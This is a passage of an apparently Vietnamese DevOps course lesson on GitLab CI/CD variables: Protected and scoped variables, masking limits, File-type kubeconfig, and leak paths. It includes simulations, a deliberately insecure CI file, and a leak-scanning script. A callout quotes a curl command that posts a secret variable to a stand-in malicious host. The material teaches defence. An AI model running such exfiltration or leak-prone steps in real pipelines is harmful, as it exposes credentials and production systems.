    console.log(&#96;  &#36;{k.padEnd(12)} &#36;{b ? &#96;&#36;{b.value}  &lt;- &#36;{b.tu}&#96; : '(không có)'}&#96;);
  }
}</code></pre>
<p>Chạy <code>node 01-ai-thay-gi.mjs</code>. Dòng đầu ghi rõ đây là mô phỏng:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/variables

test @ feature/dat-phong
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   (không có)
  DB_PASSWORD  (không có)

deploy-staging @ feature/dat-phong
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   kubeconfig-STAGING  &lt;- project
  DB_PASSWORD  (không có)

deploy-production @ main
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   kubeconfig-PROD  &lt;- project
  DB_PASSWORD  mat-khau-gia-prod  &lt;- project

deploy-production @ main (quên bảo vệ)
  NODE_ENV     production  &lt;- project
  LOG_LEVEL    debug  &lt;- project
  KUBECONFIG   (không có)
  DB_PASSWORD  (không có)</div>
<p>Đọc từng điểm (<code>&lt;-</code> chỉ tầng cấp giá trị, "không có" là job không nhận biến):</p>
<ul>
<li><code>NODE_ENV</code> của job <code>test</code> là <code>production</code>, dù tệp YAML ghi <code>test</code>. Biến project đã đè. Với Express, điều đó đổi hành vi của app ngay trong lúc test.</li>
<li><code>LOG_LEVEL</code> khai ở bốn nơi (instance, group, project, YAML); project thắng.</li>
<li><code>KUBECONFIG</code> có hai bản cùng tên, mỗi bản một environment scope. Job nhận đúng bản của mình.</li>
<li>Dòng cuối: ai đó quên bảo vệ nhánh <code>main</code>. Hai biến Protected biến mất, không có cảnh báo nào.</li>
</ul>
<p>Mô phỏng giữ: thứ tự instance → group → project đè lên biến YAML, lọc Protected, khớp scope đúng tên. Nó bỏ qua: pipeline variable, dotenv, rules, group con, scope có ký tự đại diện.</p>

<h3>Nếu người chạy pipeline tự đổi biến thì sao</h3>
<p>Pipeline variable đứng <em>trên</em> biến project. Người vai trò Developer (lập trình viên) có thể được phép truyền biến lúc chạy. Hãy tưởng tượng script gửi token tới <code>$API_HOST</code>. Ai đổi được <code>API_HOST</code> khi bấm chạy thì không cần đọc token: họ bảo job gửi token tới máy của họ.</p>
<p>GitLab có thiết lập giới hạn vai trò tối thiểu được truyền pipeline variable (trong Settings → CI/CD → Variables; tên trong API là <code>ci_pipeline_variables_minimum_override_role</code>). Các mức gồm <code>no_one_allowed</code>, <code>owner</code>, <code>maintainer</code>, <code>developer</code>. Theo tài liệu lúc soạn, namespace (không gian tên: tài khoản hoặc group) mới trên GitLab.com mặc định là <code>no_one_allowed</code>, còn bản tự cài mặc định <code>maintainer</code>. Gặp lỗi "Insufficient permissions to set pipeline variables" là do thiết lập này. Nó không ảnh hưởng biến project/group.</p>

<h3>Protected: chìa khoá chỉ đưa cho ca trực production</h3>
<p>Biến bật <strong>Protected</strong> chỉ có trong pipeline chạy trên <strong>nhánh hoặc tag được bảo vệ</strong>. "Được bảo vệ" là một thiết lập của repo: giới hạn ai được push và merge vào nhánh đó (hoặc ai được tạo tag đó). Đẩy một nhánh <code>feature/…</code> và in biến thì không thấy gì, vì biến chưa bao giờ được gửi tới job.</p>
<p>Xem hoặc bật ở Settings → Repository → <strong>Branch rules</strong> (bản GitLab cũ hơn ghi là <strong>Protected branches</strong>); với tag thì ở Settings → Repository → <strong>Protected tags</strong>. Nhánh mặc định thường đã được bảo vệ sẵn, nhưng vẫn phải kiểm lại.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Pipeline được tạo</span><span class="lz-d">GitLab biết nó chạy trên ref (tên nhánh hoặc tag) nào.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Lọc Protected</span><span class="lz-d">Ref không được bảo vệ thì mọi biến Protected bị loại.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Lọc scope</span><span class="lz-d">So environment của job với phạm vi của biến.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Runner nhận biến</span><span class="lz-d">Chỉ những biến qua được hai cửa mới nằm trong môi trường job.</span></div>
</div>
<p><strong>Merge request pipeline</strong> (pipeline của yêu cầu gộp nhánh) mặc định cần chú ý riêng. Theo tài liệu, nó chỉ được dùng biến và runner Protected khi đủ cả: project bật ô "Allow merge request pipelines to access protected variables and runners"; nhánh nguồn <em>và</em> nhánh đích đều được bảo vệ; người kích hoạt có quyền push/merge vào nhánh đích; hai nhánh cùng một project. Merge request từ <strong>fork</strong> (bản sao repo của người khác) thì không được.</p>
<p><strong>Environment scope</strong> mặc định là <code>*</code>, khớp mọi job. <code>production</code> chỉ khớp <code>production</code>; <code>review/*</code> khớp <code>review/feature-1</code>, <code>review/feature-2</code>. Scope giúp job nhận <em>đúng</em> giá trị, còn <em>chặn người</em> là việc của Protected. Hai lưu ý nữa: tài liệu khuyên đừng dùng biến có scope trong <code>rules</code> hay <code>include</code>; và tài liệu tôi đọc lúc soạn không nói bản nào thắng khi nhiều scope của cùng một tên đều khớp một job, nên đừng đặt scope chồng nhau.</p>
<div class="note-ct"><p><strong>Chuyện thật của cuongthai.com, 10/10/2026:</strong> chạy test/dev ở máy cá nhân với khoá R2 thật, nên rác test nằm trên bucket production (phải dọn tay 98 tệp), và một lượt chạy tự động gửi email thật ra ngoài. Đó là máy cá nhân, không phải GitLab, nhưng bài học y hệt: môi trường test <em>không được cầm</em> chìa khoá production. Trên GitLab, cách làm tương ứng là hai bộ biến theo scope, bộ production bật Protected.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — biến Protected vắng mặt mà job không báo gì.</strong> Biến bị lọc thì chỉ đơn giản là rỗng. <code>echo "Authorization: $API_TOKEN"</code> vẫn chạy, và lỗi hiện ra rất xa chỗ gốc (HTTP 401 từ dịch vụ khác). Cách tránh: kiểm ngay đầu script để job đỏ tại chỗ, kèm lời giải thích (cách viết ở ngay dưới hộp này). Rồi soát theo thứ tự: nhánh có được bảo vệ không → environment của job → tên biến.</p></div>
<p>Cùng một phép kiểm nhưng viết khác nhau tuỳ chỗ đặt. Trong tệp <code>.sh</code>, viết thẳng:</p>
<pre><code class="language-bash">: "&#36;{API_TOKEN:?missing API_TOKEN}"</code></pre>
<p>Trong <code>script:</code> của <code>.gitlab-ci.yml</code>, phải bọc <strong>cả dòng</strong> trong nháy đơn:</p>
<pre><code class="language-yaml">deploy:
  script:
    # Bọc CẢ dòng trong nháy đơn, nếu không YAML hiểu sai dấu ":" đầu dòng
    - ': "&#36;{API_TOKEN:?missing API_TOKEN}"'
    - ./deploy.sh</code></pre>
<p>Lý do: không bọc thì YAML đọc dấu <code>:</code> đầu dòng theo cú pháp của nó (cặp khoá và giá trị), không giao cho shell một chuỗi lệnh. Khi thử bằng <code>js-yaml</code> lúc soạn, dạng không bọc bị báo lỗi <code>incomplete explicit mapping pair</code>, còn dạng bọc đọc ra đúng một chuỗi. Nháy đơn nói với YAML "đây là một chuỗi"; nháy kép bên trong vẫn tới shell nguyên vẹn.</p>

<h3>Masked: che trong log, kèm điều kiện</h3>
<p>Mỗi biến có một mức hiển thị (visibility). <strong>Visible</strong>: không hạn chế. <strong>Masked</strong>: giá trị trong log job bị thay bằng <code>[MASKED]</code>. <strong>Masked and hidden</strong>: che trong log và không xem lại được giá trị ở trang Settings; chỉ chọn được lúc tạo biến mới. Theo tài liệu, từ GitLab 18.3 mức mặc định khi tạo biến là Masked; máy chủ công ty bạn có thể cũ hơn, nên nhìn ô trước khi bấm lưu.</p>
<p>Không phải giá trị nào cũng che được. Điều kiện: <strong>một dòng, không khoảng trắng, từ 8 ký tự</strong>, và không trùng tên một biến đang có. Nếu bật "Expand variable reference" (cho phép <code>$TÊN</code> bên trong giá trị được thay ra), ký tự không phải chữ cái hoặc chữ số chỉ được là <code>_ : @ - + . ~ = /</code>. Tắt ô đó thì mọi ký tự đều được; tài liệu khuyên tắt cho biến cần che.</p>
<p>Bảy giá trị giả trong <code>gia-tri-thu.json</code> và bộ kiểm điều kiện:</p>
<pre><code class="language-json">[
  { "key": "API_TOKEN", "value": "tok-gia-9f3a1c77", "expand": false },
  { "key": "PIN", "value": "483920", "expand": false },
  { "key": "CAU_MAT_KHAU", "value": "ngua xanh an co", "expand": false },
  { "key": "DB_PASSWORD", "value": "Xk9!mật?khẩu", "expand": true },
  { "key": "DB_PASSWORD_2", "value": "Xk9!gia#2026?ok", "expand": false },
  { "key": "KUBECONFIG", "value": "apiVersion: v1&#92;nkind: Config", "expand": false },
  { "key": "MOI_TRUONG", "value": "NODE_ENV", "expand": false }
]</code></pre>
<pre><code class="language-javascript">// MÔ PHỎNG: ô "Masked" của GitLab nhận hay từ chối một giá trị.
import fs from 'node:fs';

console.log('MÔ PHỎNG (không phải GitLab thật) — điều kiện theo docs.gitlab.com/ci/variables');
const ds = JSON.parse(fs.readFileSync(new URL('gia-tri-thu.json', import.meta.url), 'utf8'));
const tenBienKhac = new Set(['NODE_ENV', 'CI_COMMIT_SHA', ...ds.map((b) =&gt; b.key)]);

function lyDoTuChoi({ value, expand }) {
  const loi = [];
  if (value.includes('&#92;n')) loi.push('nhiều dòng');
  else if (/&#92;s/.test(value)) loi.push('có khoảng trắng');
  if (value.length &lt; 8) loi.push('ngắn hơn 8 ký tự');
  if (tenBienKhac.has(value)) loi.push('trùng tên một biến');
  // bật "Expand variable reference" thì chỉ được chữ, số và _ : @ - + . ~ = /
  if (expand &amp;&amp; !/^[A-Za-z0-9_:@&#92;-+.~=/&#92;s]*$/.test(value)) loi.push('ký tự không cho phép khi bật expand');
  return loi;
}

for (const b of ds) {
  const loi = lyDoTuChoi(b);
  const kq = loi.length ? &#96;TỪ CHỐI: &#36;{loi.join('; ')}&#96; : 'che được';
  console.log(&#96;&#36;{b.key.padEnd(14)} expand=&#36;{b.expand ? 'bật' : 'tắt'}  &#36;{kq}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — điều kiện theo docs.gitlab.com/ci/variables
API_TOKEN      expand=tắt  che được
PIN            expand=tắt  TỪ CHỐI: ngắn hơn 8 ký tự
CAU_MAT_KHAU   expand=tắt  TỪ CHỐI: có khoảng trắng
DB_PASSWORD    expand=bật  TỪ CHỐI: ký tự không cho phép khi bật expand
DB_PASSWORD_2  expand=tắt  che được
KUBECONFIG     expand=tắt  TỪ CHỐI: nhiều dòng
MOI_TRUONG     expand=tắt  TỪ CHỐI: trùng tên một biến</div>
<p>Mã PIN 6 số không che được. Mật khẩu có <code>!</code> hay <code>?</code> thì phải tắt expand. Kubeconfig nhiều dòng thì <strong>không bao giờ che được</strong>. Giao diện thật sẽ từ chối lưu; mô phỏng chỉ lặp lại các điều kiện trên.</p>

<h3>Che được rồi vẫn lọt: chỉ đúng chuỗi đã lưu mới bị thay</h3>
<p>Ví dụ gần với dân Node: <code>DATABASE_URL</code> của Prisma được đặt Masked. App lỗi và in riêng mật khẩu tách ra từ URL. Chuyện gì xảy ra?</p>
<pre><code class="language-javascript">// MÔ PHỎNG bộ che log: chỉ thay ĐÚNG chuỗi đã lưu. Mọi giá trị đều giả.
console.log('MÔ PHỎNG (không phải GitLab Runner thật) — theo mục "Mask a CI/CD variable" của docs.gitlab.com');
const DATABASE_URL = 'postgresql://labflow:' + 'Mk-gia-77-xyz' + '@db.noi-bo:5432/labflow';
const biMatDaChe = [DATABASE_URL];
const che = (dong) =&gt; biMatDaChe.reduce((s, v) =&gt; s.split(v).join('[MASKED]'), dong);
const log = (nhan, dong) =&gt; console.log(&#96;&#36;{nhan.padEnd(24)} &#36;{che(dong)}&#96;);

const url = new URL(DATABASE_URL);
log('in nguyên giá trị', DATABASE_URL);
log('nằm giữa câu lỗi', &#96;Error: cannot reach &#36;{DATABASE_URL} (timeout)&#96;);
log('chỉ in mật khẩu', &#96;auth failed, password="&#36;{url.password}"&#96;);
log('in từng phần', &#96;host=&#36;{url.hostname} user=&#36;{url.username} pass=&#36;{url.password}&#96;);
log('mã hoá URL', &#96;GET /health?db=&#36;{encodeURIComponent(DATABASE_URL)}&#96;);
log('base64', Buffer.from(DATABASE_URL).toString('base64'));
log('đảo ngược', [...DATABASE_URL].reverse().join(''));</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab Runner thật) — theo mục "Mask a CI/CD variable" của docs.gitlab.com
in nguyên giá trị        [MASKED]
nằm giữa câu lỗi         Error: cannot reach [MASKED] (timeout)
chỉ in mật khẩu          auth failed, password="Mk-gia-77-xyz"
in từng phần             host=db.noi-bo user=labflow pass=Mk-gia-77-xyz
mã hoá URL               GET /health?db=postgresql%3A%2F%2Flabflow%3AMk-gia-77-xyz%40db.noi-bo%3A5432%2Flabflow
base64                   cG9zdGdyZXNxbDovL2xhYmZsb3c6TWstZ2lhLTc3LXh5ekBkYi5ub2ktYm86NTQzMi9sYWJmbG93
đảo ngược                wolfbal/2345:ob-ion.bd@zyx-77-aig-kM:wolfbal//:lqsergtsop</div>
<p>Chỉ hai dòng đầu bị che. Mật khẩu đứng một mình không phải chuỗi đã lưu. Bản mã hoá URL, base64 hay đảo ngược cũng vậy. Mô phỏng này chỉ thay đúng chuỗi; runner thật có thể xử lý thêm vài trường hợp, nhưng đừng dựa vào điều đó. Tài liệu GitLab nói thẳng: masking <em>không bảo đảm</em> ngăn được người cố ý lấy giá trị.</p>
<p>Muốn mật khẩu riêng cũng được che, hãy tạo nó thành một biến riêng bật Masked, rồi ghép URL trong script.</p>
<div class="callout danger"><p><strong>Góc kẻ xấu.</strong> Ai viết được lệnh trong job có biến thì lấy được biến, che hay không cũng vậy. Tài liệu GitLab đưa đúng ví dụ này, một dòng gửi biến ra ngoài:</p>
<pre><code class="language-bash">curl --request POST --data "secret_variable=$SECRET_VARIABLE" "https://maliciouswebsite.abcd/"</code></pre>
<p>(Không chạy trong bài.) Log không có gì để che, vì giá trị đi theo đường mạng. Cùng họ chuyện này, bên GitHub Actions: tháng 3/2025, action phổ biến <code>tj-actions/changed-files</code> bị chèn mã làm lộ bí mật trong log CI (CVE-2025-30066). Mã của người khác chạy trong job là mã cầm được biến của bạn. Phòng: Protected, review mọi thay đổi tệp CI, ghim phiên bản <code>include</code> (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>), và đọc mã trước khi chạy pipeline cho merge request từ fork — tài liệu cảnh báo chạy trong project cha thì fork đó chạm được biến.</p></div>

<h3>Biến kiểu File: đưa đường dẫn, không đưa nội dung</h3>
<p>Biến có hai kiểu. <strong>Variable</strong>: biến môi trường chứa giá trị. <strong>File</strong>: runner ghi giá trị ra một tệp tạm, còn biến môi trường chứa <strong>đường dẫn</strong> tới tệp. Liên tưởng: thay vì đọc to mật mã cho người ta, bạn đưa số ngăn tủ có phong bì.</p>
<p><strong>kubeconfig</strong> là tệp YAML chứa địa chỉ cụm, danh tính đăng nhập và context (cặp "cụm + người dùng + namespace" đang chọn). <code>kubectl</code> tự đọc biến môi trường <code>KUBECONFIG</code> và hiểu nó là đường dẫn. Vì vậy một biến kiểu File tên <code>KUBECONFIG</code> chạy được ngay, không cần dòng chuyển đổi nào. Chi tiết về cụm sẽ học kỹ ở khoá <a href="/courses/kubernetes">Kubernetes</a> (đang soạn).</p>
<p>Script <code>ci-kiem-kube.sh</code> (trong repo đặt thành <code>ci/kiem-kube.sh</code>) chặn một tai nạn rất thật: deploy nhầm cụm.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dùng: ./ci/kiem-kube.sh &lt;tên-context-mong-đợi&gt;
# KUBECONFIG là biến kiểu File: giá trị của nó là ĐƯỜNG DẪN tới tệp.
set -euo pipefail
mong="$1"
: "&#36;{KUBECONFIG:?thiếu KUBECONFIG (biến protected trên ref không bảo vệ, hoặc sai environment scope)}"
test -s "$KUBECONFIG" || { echo "KUBECONFIG không trỏ tới một tệp có nội dung" &gt;&amp;2; exit 1; }
thuc="$(kubectl config current-context)"
if [ "$thuc" != "$mong" ]; then
  echo "SAI CỤM: đang là '$thuc', cần '$mong'" &gt;&amp;2
  exit 1
fi
echo "đúng cụm: $thuc"</code></pre>
<p><code>: "&#36;{KUBECONFIG:?…}"</code> dừng script kèm lời nhắn nếu biến rỗng. <code>test -s</code> hỏi "tệp có tồn tại và không rỗng không". Chương trình dưới đóng vai runner (ghi tệp tạm), rồi chạy <code>bash</code> và <code>kubectl</code> thật. Chạy <code>chmod +x ci-kiem-kube.sh</code> trước:</p>
<pre><code class="language-javascript">// Phần "GitLab ghi tệp tạm" là MÔ PHỎNG; bash và kubectl là THẬT (không nối tới cụm nào).
import fs from 'node:fs';
import { spawnSync } from 'node:child_process';
import { randomBytes } from 'node:crypto';
import { fileURLToPath } from 'node:url';

console.log('MÔ PHỎNG phần GitLab ghi tệp tạm (docs.gitlab.com/ci/variables); bash + kubectl chạy thật');
const goc = fileURLToPath(new URL('tmp/', import.meta.url));
fs.rmSync(goc, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{goc}labflow.tmp&#96;, { recursive: true });

const token = 'token-gia-' + randomBytes(6).toString('hex'); // sinh lúc chạy, không dùng được ở đâu
const kubeconfig = &#96;apiVersion: v1
kind: Config
current-context: labflow-staging
clusters:
- name: staging
  cluster: { server: https://127.0.0.1:20400 }
users:
- name: deployer
  user: { token: &#36;{token} }
contexts:
- name: labflow-staging
  context: { cluster: staging, user: deployer, namespace: labflow }
&#96;;
const tep = &#96;&#36;{goc}labflow.tmp/KUBECONFIG&#96;;
fs.writeFileSync(tep, kubeconfig, { mode: 0o600 });

const env = { PATH: process.env.PATH, HOME: goc, KUBECONFIG: tep };
const script = fileURLToPath(new URL('ci-kiem-kube.sh', import.meta.url));
function chay(lenh, them = {}) {
  console.log(&#96;&#92;n$ &#36;{lenh.split(script).join('./ci/kiem-kube.sh')}&#96;);
  const r = spawnSync('bash', ['-c', lenh], { env: { ...env, ...them }, encoding: 'utf8', timeout: 15000 });
  const ra = (r.stdout + r.stderr).split(goc).join('/builds/').split(script).join('./ci/kiem-kube.sh');
  process.stdout.write(ra);
  if (r.status !== 0) console.log(&#96;(mã thoát &#36;{r.status})&#96;);
}

chay('echo "$KUBECONFIG"');
chay('printenv | grep -c token-gia || true');
chay(&#96;"&#36;{script}" labflow-staging&#96;);
chay(&#96;"&#36;{script}" labflow-production&#96;);
chay('kubectl config view | grep -n token');
chay('cat "$KUBECONFIG" | grep -n token');
chay(&#96;"&#36;{script}" labflow-staging&#96;, { KUBECONFIG: '' });
fs.rmSync(goc, { recursive: true, force: true });</code></pre>
<div class="out">MÔ PHỎNG phần GitLab ghi tệp tạm (docs.gitlab.com/ci/variables); bash + kubectl chạy thật

$ echo "$KUBECONFIG"
/builds/labflow.tmp/KUBECONFIG

$ printenv | grep -c token-gia || true
0

$ "./ci/kiem-kube.sh" labflow-staging
đúng cụm: labflow-staging

$ "./ci/kiem-kube.sh" labflow-production
SAI CỤM: đang là 'labflow-staging', cần 'labflow-production'
(mã thoát 1)

$ kubectl config view | grep -n token
17:    token: REDACTED

$ cat "$KUBECONFIG" | grep -n token
9:  user: { token: token-gia-fce9911f3cd1 }

$ "./ci/kiem-kube.sh" labflow-staging
./ci/kiem-kube.sh: line 6: KUBECONFIG: thiếu KUBECONFIG (biến protected trên ref không bảo vệ, hoặc sai environment scope)
(mã thoát 1)</div>
<p>Đọc theo thứ tự lệnh:</p>
<ul>
<li><code>echo "$KUBECONFIG"</code> chỉ ra đường dẫn. <code>printenv</code> không chứa token (đếm được 0). Đây là cái lợi tài liệu nêu: in môi trường không làm lộ nội dung.</li>
<li>Script nhận <code>labflow-staging</code> và từ chối khi mong <code>labflow-production</code>.</li>
<li><code>kubectl config view</code> tự giấu token (<code>REDACTED</code>). <code>cat</code> thì in nguyên token ra. Nhiều dòng nên không bật Masked được: một lệnh <code>cat</code> khi gỡ lỗi là lộ.</li>
<li>Lần cuối biến rỗng (giống Protected trên nhánh thường): script đỏ ngay và nói lý do. Số dòng, chữ của thông báo bash có thể khác trên máy bạn.</li>
</ul>
<p>Đường dẫn <code>/builds/…</code> trong output là tên chương trình đổi cho gọn; runner thật đặt tệp ở chỗ của nó. Vài điều theo tài liệu: không khai được biến kiểu File trong <code>.gitlab-ci.yml</code>, chỉ ở Settings hoặc API; công cụ cần tệp mới nên dùng kiểu File (ví dụ trong tài liệu là chứng chỉ <code>KUBE_CA_PEM</code>). Nếu project được cấp GitLab agent cho Kubernetes, GitLab có sẵn một biến <code>KUBECONFIG</code> của riêng nó; biến bạn tự đặt cùng tên sẽ đè lên. Khoá SSH dạng File để deploy VPS học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-3-deploy-vps">bài 8.3</a>.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "base64 kubeconfig thành một dòng cho che được".</strong> Chuỗi base64 một dòng đúng là qua được điều kiện Masked. Nhưng job phải giải mã mới dùng được, và bản đã giải mã không phải chuỗi đã lưu: nó không được che. Bạn còn mất lợi thế của kiểu File. Cách tránh: để kiểu File, không bao giờ <code>cat</code> nó, bật Protected và scope, và cấp cho kubeconfig đó quyền hẹp nhất có thể.</p></div>

<h3>Biến rò bằng những đường nào</h3>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Log job</div><div class="lz-nsub"><code>env</code>, <code>printenv</code>, <code>set -x</code>, <code>cat</code> tệp bí mật, thông báo lỗi in từng phần.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Log gỡ lỗi</div><div class="lz-nsub"><code>CI_DEBUG_TRACE: "true"</code> in nội dung mọi biến job có.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Artifact và dotenv</div><div class="lz-nsub">Tệp job giữ lại: người xem pipeline tải về được; che log không áp dụng.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Mã chạy trong job</div><div class="lz-nsub">Merge request lạ, thư viện phụ thuộc, tệp include bị sửa.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Git</div><div class="lz-nsub">Bí mật ghi trong <code>variables:</code> nằm trong lịch sử commit.</div></div></div>
</div>
<p>Tài liệu GitLab gọi debug logging là rủi ro bảo mật nghiêm trọng; khi bật bằng biến trong YAML hoặc giao diện, log gỡ lỗi chỉ người vai trò Developer trở lên xem được — vẫn là rất nhiều người. Về dotenv, tài liệu dặn: không đưa mật khẩu, API key hay token vào tệp dotenv, vì người dùng pipeline đọc được nội dung.</p>
<p>Đây là một tệp CI viết sai có chủ ý, <code>xau.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">variables:
  CI_DEBUG_TRACE: "true"
  DB_PASSWORD: "mat-khau-gia-trong-repo"

deploy:
  script:
    - env | sort
    - set -x
    - cat "$KUBECONFIG"
    - cp "$KUBECONFIG" ./kubeconfig
    - echo "DB_URL=postgresql://app:$DB_PASSWORD@db/labflow" &gt;&gt; build.env
  artifacts:
    paths: [.]
    reports:
      dotenv: build.env</code></pre>
<p>Bản đã sửa, <code>sach.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">deploy:
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - ./ci/kiem-kube.sh labflow-production
    - echo "IMAGE_TAG=$CI_COMMIT_SHORT_SHA" &gt;&gt; build.env
  artifacts:
    paths: [bao-cao/]
    reports:
      dotenv: build.env</code></pre>
<p>Và một bộ soi nhỏ tự viết để bắt các mẫu trên. Chạy <code>node 05-soi-ro-ri.mjs xau.gitlab-ci.yml</code> rồi với <code>sach.gitlab-ci.yml</code>:</p>
<pre><code class="language-javascript">// Bộ soi tự viết: tìm vài mẫu hay làm rò trong tệp CI. Không phải công cụ của GitLab.
import fs from 'node:fs';
import yaml from 'js-yaml';

const tep = process.argv[2];
const ci = yaml.load(fs.readFileSync(tep, 'utf8'));
const TEN_BI_MAT = /PASSWORD|TOKEN|SECRET|KEY|KUBECONFIG/;
const luatDong = [
  [/^(env|printenv)(&#92;s|$)/, 'in toàn bộ biến môi trường ra log'],
  [/set -[a-z]*x/, 'set -x in mọi lệnh sau khi mở biến'],
  [/&#92;bcat&#92;b.*&#92;$&#92;{?&#92;w*(KUBECONFIG|KEY|TOKEN)/, 'cat tệp bí mật: nội dung không được che'],
  [/&#92;bcp&#92;b.*&#92;$&#92;{?KUBECONFIG/, 'chép tệp bí mật vào thư mục dự án'],
  [/(PASSWORD|TOKEN|SECRET).*&gt;&gt;?&#92;s*&#92;S+&#92;.env/, 'ghi bí mật vào tệp dotenv'],
];
const loi = [];
const soBien = (noi, bien = {}) =&gt; {
  for (const [k, v] of Object.entries(bien)) {
    if (k === 'CI_DEBUG_TRACE' &amp;&amp; String(v) === 'true') loi.push(&#96;&#36;{noi}: CI_DEBUG_TRACE in mọi biến của job&#96;);
    else if (TEN_BI_MAT.test(k) &amp;&amp; !String(v).startsWith('$')) loi.push(&#96;&#36;{noi}: &#36;{k} ghi thẳng trong repo&#96;);
  }
};
soBien('variables', ci.variables);
for (const [ten, job] of Object.entries(ci)) {
  if (!job?.script) continue;
  soBien(ten, job.variables);
  for (const dong of job.script) {
    for (const [mau, vi] of luatDong) if (mau.test(dong)) loi.push(&#96;&#36;{ten}: "&#36;{dong.slice(0, 22)}…" &#36;{vi}&#96;);
  }
  if (job.artifacts?.paths?.includes('.')) loi.push(&#96;&#36;{ten}: artifacts gói cả thư mục làm việc&#96;);
}
console.log(&#96;--- &#36;{tep.split('/').pop()}: &#36;{loi.length} chỗ rò&#96;);
for (const l of loi) console.log(&#96;  &#36;{l}&#96;);</code></pre>
<div class="out">--- xau.gitlab-ci.yml: 8 chỗ rò
  variables: CI_DEBUG_TRACE in mọi biến của job
  variables: DB_PASSWORD ghi thẳng trong repo
  deploy: "env | sort…" in toàn bộ biến môi trường ra log
  deploy: "set -x…" set -x in mọi lệnh sau khi mở biến
  deploy: "cat "$KUBECONFIG"…" cat tệp bí mật: nội dung không được che
  deploy: "cp "$KUBECONFIG" ./kub…" chép tệp bí mật vào thư mục dự án
  deploy: "echo "DB_URL=postgresq…" ghi bí mật vào tệp dotenv
  deploy: artifacts gói cả thư mục làm việc
--- sach.gitlab-ci.yml: 0 chỗ rò</div>
<p>Bộ soi này chỉ tìm vài mẫu chữ trong <code>script</code> và <code>variables</code>. "0 chỗ rò" nghĩa là không dính mẫu nào, không phải là an toàn. Nó không nhìn được vào script <code>.sh</code>, không hiểu <code>include</code>. Máy quét bí mật thật sẽ học ở khoá DevSecOps.</p>
<p>Hai chi tiết cú pháp hay gây nhầm. Muốn giữ nguyên ký tự <code>$</code> để GitLab đừng coi là biến, viết <code>$$</code>. Và <code>after_script</code> chạy ở shell riêng: biến bạn <code>export</code> trong <code>script</code> không còn ở đó.</p>
<p><strong>Lỡ lộ rồi thì sao?</strong> Thu hồi và cấp lại giá trị ở dịch vụ gốc <em>trước tiên</em>, sau đó cập nhật biến, xoá log/artifact của job (nút erase), rồi tìm xem giá trị cũ đã bị dùng chưa. Xoá log không làm giá trị đã bị chép đi quay về.</p>

<h3>Chạy thử 2: tự thấy Protected và scope trên GitLab của bạn</h3>
<p>Cách bấm: Settings → CI/CD → Variables → Add variable. Cách làm bằng API (giao diện lập trình) cho lặp lại được: tạo một access token (mã truy cập) có scope <code>api</code> với hạn ngắn, rồi dùng <code>tao-bien.sh</code>. Token được đọc bằng <code>read -s</code> nên không hiện trên màn hình và không nằm trong lịch sử shell.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Tạo hai biến GIẢ qua API. Chạy trong thư mục b74. PROJECT_ID xem ở trang chính của project.
set -euo pipefail
: "&#36;{PROJECT_ID:?đặt PROJECT_ID trước}"
read -r -s -p "Access token (scope api): " GITLAB_TOKEN; echo
api="https://gitlab.com/api/v4/projects/$PROJECT_ID/variables"

printf 'apiVersion: v1&#92;nkind: Config&#92;ncurrent-context: gia&#92;n' &gt; kubeconfig-gia.yaml

curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" &#92;
  --form "key=KUBECONFIG" --form "value=&lt;kubeconfig-gia.yaml" &#92;
  --form "variable_type=file" --form "environment_scope=staging" &gt; /dev/null

curl --fail --silent --show-error --header "PRIVATE-TOKEN: $GITLAB_TOKEN" "$api" &#92;
  --form "key=API_TOKEN" --form "value=tok-gia-$(openssl rand -hex 8)" &#92;
  --form "masked=true" --form "protected=true" &gt; /dev/null

rm kubeconfig-gia.yaml
echo "đã tạo 2 biến"</code></pre>
<p>Chạy script bằng <code>PROJECT_ID=12345678 bash tao-bien.sh</code> (thay số bằng ID project của bạn).</p>
<p>Hai job <code>xem-*</code> phải có mặt trên cả nhánh thường lẫn <code>main</code>. Pipeline của nhánh nào thì đọc <code>.gitlab-ci.yml</code> của nhánh đó, nên chỉ push lên <code>thu-bien</code> thì <code>main</code> chưa có hai job này. Làm theo thứ tự:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Nhánh thu-bien</span><span class="lz-d">Push tệp thử, đọc 2 log trên nhánh không bảo vệ.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Gộp tạm vào main</span><span class="lz-d">Qua merge request; đọc 2 log trên nhánh được bảo vệ.</span></div>
